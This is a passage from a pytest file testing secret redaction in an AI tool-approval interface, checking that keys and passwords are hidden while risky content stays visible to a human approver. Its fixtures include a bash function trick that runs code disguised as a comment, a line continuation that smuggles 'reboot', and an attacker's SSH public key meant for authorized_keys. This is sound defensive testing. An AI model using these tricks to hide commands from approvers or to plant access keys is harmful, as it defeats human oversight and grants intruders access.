        f'#!/bin/bash\nComment:() {{ "${{@:2}}"; }}\n# ***\n{code}***\necho installed\n'
    )


def test_base64_shaped_code_between_markers_is_not_a_key():
    """"/tmp/payload" is valid base64 of whole quads; it decodes to no key."""
    from tldw_chatbook.MCP.redaction import redact_text_spans

    text = "-----BEGIN PRIVATE KEY-----\n/tmp/payload\n-----END PRIVATE KEY-----\n"
    assert redact_text_spans(text).text == "***\n/tmp/payload\n***\n"


def test_a_short_line_inside_a_key_body_stays_visible(private_keys):
    """Base64 lines share one width, but for the last: a short line that a
    real key would not have is shown, even when the body still decodes.
    (A short line right after a hidden run is hidden as a key's last line.)"""
    from tldw_chatbook.MCP.redaction import redact_text_spans

    lines = private_keys["pkcs8"].splitlines()
    lines[1:2] = [lines[1][:8], lines[1][8:]]
    shown = redact_text_spans("\n".join(lines) + "\n").text
    assert f"\n{lines[1]}\n" in shown and lines[2] not in shown


def test_a_short_line_after_a_hidden_run_is_hidden(private_keys):
    """Security re-review (round 6): a failed check showed a key's last line."""
    from tldw_chatbook.MCP.redaction import redact_text_spans

    lines = private_keys["pkcs8"].splitlines()
    lines[2:3] = [lines[2][:8], lines[2][8:]]
    lines[-2] = lines[-2][:12] + "=="
    shown = redact_text_spans("\n".join(lines) + "\n").text
    assert lines[2] not in shown and lines[-2] not in shown
    escaped = "\\n".join(lines)  # one JSON-escaped string
    assert lines[-2] not in redact_text_spans(escaped).text


# The secret-name rules' rows live in test_redaction_corpus.py (round 7).


# -- Round 8: Details reads long text in windows, so no regex pass holds the
# GIL for long; a window never cuts through anything a span could cover. ---

_PAD = ("p" * 63 + "\n") * 1023  # the first window cut lands 64 characters later


def _windowed(text, monkeypatch, path=None):
    """The windowed result, after checking it read windows and matches the
    one-pass result (``limit`` takes the one-pass path)."""
    from tldw_chatbook.MCP import redaction

    sizes: list[int] = []
    real = redaction._redact_spans
    monkeypatch.setattr(redaction, "_redact_spans", lambda text, *a: sizes.append(len(text)) or real(text, *a))
    windowed = redaction.redact_text_spans(text, path=path)
    assert len(sizes) > 1 and max(sizes) < len(text)
    same = windowed == redaction.redact_text_spans(text, limit=len(text), path=path)
    assert same  # a bool: pytest's diff of two megabyte strings takes minutes
    return windowed.text


def test_a_window_never_starts_on_a_continued_line(monkeypatch):
    """Round 16: ``alias \\`` then ``pwd=reboot`` is one statement, so its
    second line starts none; a window cut there would read it as a start."""
    line = "x" * 56 + " alias \\\n"  # its line break is the first window cut
    assert len(_PAD + line) == 64 * 1024 + 1
    assert "pwd=reboot" in _windowed(_PAD + line + "pwd=reboot\n" + "x\n" * 2000, monkeypatch)


@pytest.mark.parametrize("name", ["rsa", "pkcs8", "encrypted"])
def test_a_key_across_a_window_cut_stays_hidden_whole(private_keys, monkeypatch, name):
    key = private_keys[name]
    shown = _windowed(_PAD + key + "tail\n" * 2000, monkeypatch)
    assert [line for line in _key_lines(key) if line in shown] == []


@pytest.mark.parametrize(
    "text, secret",
    [
        ("[db]\n" + _PAD + "x\n" * 99 + "password = letmein\n" + "x\n" * 2000, "letmein"),  # config carries on
        # No cut after an open block: the first cut lands before it.
        (_PAD + "x\n" * 99 + "# -----BEGIN PRIVATE KEY\n" + _PAD * 2 + "A" * 64 + "\n", "A" * 64),
        (
            _PAD + "x\n" * 99 + "-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END EC PRIVATE KEY-----\n"
            + _PAD * 2 + "B" * 64 + "\n",
            "B" * 64,
        ),
        # A window that starts like a URL is not read as one URL.
        ("a b\n" + _PAD + "y" * 60 + "\nhttps://h.example/?\naccess_token=s3cr3t\n" + "x\n" * 2000, "s3cr3t"),
        # Round 9: a value named by its sibling.
        (_PAD + "name: DB_PASSWORD" + " " * 60 + "\nvalue: s3cret-value\n" + "x\n" * 2000, "s3cret-value"),
        # Round 10: a pair with its value first (its name lies past the match).
        (_PAD + "value: s3cret-value" + " " * 60 + "\nname: DB_PASSWORD\n" + "x\n" * 2000, "s3cret-value"),
        # Round 14: a cut may land on an indented line, inside a k8s pair.
        (_PAD + "- name: DB_PASSWORD" + " " * 60 + "\n  value: s3cret-value\n" + "x\n" * 2000, "s3cret-value"),
    ],
    ids=["section", "unterminated-begin", "mismatched-end", "url-window", "name-value", "value-name", "k8s-indented"],
)
def test_nothing_a_span_covers_is_cut_by_a_window(monkeypatch, text, secret):
    assert secret not in _windowed(text, monkeypatch)


@pytest.mark.parametrize("indent", ["", "  "], ids=["flush", "indented"])
def test_a_json_value_on_the_next_line_is_not_cut_by_a_window(monkeypatch, indent):
    """Rule C (a): a next-line value is hidden in JSON only; anywhere else, a
    script or a shell-sourced .env, it shows. Round 14: a cut may land on an
    indented line (only a YAML block, now dropped, needed a flush one)."""
    text = _PAD + '"password":' + " " * 60 + f'\n{indent}"s3cretvalue"\n' + "x\n" * 2000
    assert "s3cretvalue" not in _windowed(text, monkeypatch, path="app.json")
    assert "s3cretvalue" in _windowed(text, monkeypatch, path=".env")
    assert "s3cretvalue" in _windowed(text, monkeypatch)


def test_the_written_files_language_covers_only_its_content_in_the_summary():
    """Round 12 (Minor 5): with ``path: app.json``, a sibling argument is
    judged as text with no file name, so its next-line value shows."""
    from tldw_chatbook.Chat.approval_formatting import summarize_arguments

    body = '"token":\n"QUJD"'
    shown = summarize_arguments({"path": "app.json", "content": body})
    sibling = summarize_arguments({"path": "app.json", "script": body})  # one each: the summary clips
    assert '"content":"\\"token\\":\\n\\"***\\""' in shown and '"script":"\\"token\\":\\n\\"QUJD\\""' in sibling


def test_a_token_or_url_across_a_line_break_shows():
    """Rule C (round 12): no clause lets a token after ``basic`` or a URL
    read across lines hide the next line (a shell runs it)."""
    from tldw_chatbook.MCP.redaction import redact_text_spans

    assert redact_text_spans("echo basic\n/usr/local/bin/x1234567890abcdef\n").text.endswith("/x1234567890abcdef\n")
    assert redact_text_spans("Authorization: Basic dXNlcjpwYXNzd29yZDEy\n").text == "Authorization: ***\n"
    assert redact_text_spans("https://h.example/?token=a\nreboot\n").text == "https://h.example/?token=***\nreboot\n"


def test_a_far_closing_quote_costs_the_summary_no_whole_read():
    """Round 11 (Minor 2): a megabyte between triple quotes cost the
    UI-thread summary a full pass (364 ms). Round 14: nothing reads past the
    margin, since no quoted value runs past its line."""
    from tldw_chatbook.Chat.approval_formatting import summarize_row_arguments

    text = 'x = """' + "a\n" * 500_000 + '"""'
    best = min(_seconds(lambda: summarize_row_arguments({"arguments": {"content": text}})) for _ in range(3))
    assert best < 0.1, f"the summary took {best:.2f}s"


def test_a_public_key_shows_after_a_secret_flag_and_in_the_target():
    """Round 10 (Major 2): a public key grants access; it is no secret, so the
    approver must read it wherever it arrives."""
    from tldw_chatbook.Chat.approval_presentation import _display_target
    from tldw_chatbook.MCP.redaction import is_secret_name, redact_args

    key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq attacker@evil"
    argv = ["--ssh-key", key, "--deploy-key=ssh-rsa AAAAB3NzaC1yc2E x@y"]
    assert redact_args(argv, secret_name=is_secret_name) == argv
    # Round 11: only a whole public-key line is exempt, not its prefix
    # (round 19: in argv a value with a space shows, by Rule B).
    assert redact_args(["--password", "ssh-rsa hunter2"], secret_name=is_secret_name) == ["--password", "ssh-rsa hunter2"]
    assert redact_args(["--password", "ssh-rsa"], secret_name=is_secret_name) == ["--password", "***"]
    # Round 12: an authorized_keys line with options is one, command and all.
    line = 'command="/usr/bin/backup",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 x@y'
    assert redact_args(["--ssh-key", line, f"--ssh-key={line}"], secret_name=is_secret_name)[1:] == [line, f"--ssh-key={line}"]
    # Round 13: comment lines sit between keys only under an SSH name.
    keys = "# hunter2\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5 u"
    assert redact_args(["--password", keys], secret_name=is_secret_name)[1:] == [keys]  # round 19: over lines
    assert redact_args(["--ssh-key", keys, f"--ssh-key={keys}"], secret_name=is_secret_name)[1:] == [keys, f"--ssh-key={keys}"]
    # Round 14: an SSH name that names a secret is no SSH name.
    for flag in ("--ssh-password", "--ssh-private-key", "--ssh-token"):
        assert redact_args([flag, "hunter2", f"{flag}=hunter2"], secret_name=is_secret_name)[1:] == ["***", f"{flag}=***"]
    assert key in _display_target({"name": "web-1", "ssh_keys": [key]}, "mcp")


def test_a_url_over_lines_is_read_line_by_line(monkeypatch):
    """Rule C (round 12): a URL over lines was read as one, and urlsplit
    dropped the line breaks, so every line after it vanished into a value."""
    text = "https://h.example/?q=1\n" + "x\n" * 40_000 + "&access_token=s3cr3t"
    shown = _windowed(text, monkeypatch)
    assert shown.endswith("x\n&access_token=***") and shown.count("\n") == text.count("\n")


@pytest.mark.parametrize(
    "text",
    [
        _PAD + 'password = """\n' + "s3cret-line\n" * 10 + '"""\n' + "x\n" * 2000,
        # Round 9: a """ inside quotes or a comment.
        "x = \'\"\"\"\'\n" + _PAD + 'password = """\n' + "s3cret-line\n" * 60 + '"""\n' + "x\n" * 2000,
        _PAD + "password = \'\'\'\n" + "s3cret-line\n" * 60 + "\'\'\'\n" + "x\n" * 2000,
    ],
    ids=["triple-quoted", "quoted-triple-quote", "literal-triple-quote"],
)
def test_a_text_with_a_triple_quote_is_read_in_windows(monkeypatch, text):
    """Round 14: no quoted value runs past its line, so a triple quote no
    longer makes long text one pass (rounds 9-13), and its lines show."""
    assert "s3cret-line" in _windowed(text, monkeypatch, path="a.py")


def test_a_flood_of_begin_lines_stays_linear():
    """Round 9 (Major): each BEGIN without an END searched to the end of the
    text for one, so 37k of them took 5.4 s of CPU (0.37 s before round 8)."""
    from tldw_chatbook.Chat.approval_presentation import _display_target
    from tldw_chatbook.MCP.redaction import redact_text_spans
    from tldw_chatbook.UI.Console_Modules.approval_details import iter_redacted_details

    flood = "-----BEGIN PRIVATE KEY-----\n" * 37_000
    for run in (
        lambda: redact_text_spans(flood),
        lambda: list(iter_redacted_details([{"command": flood}])),
        lambda: _display_target({"command": flood}, "local"),
    ):
        assert _seconds(run) < 2.0
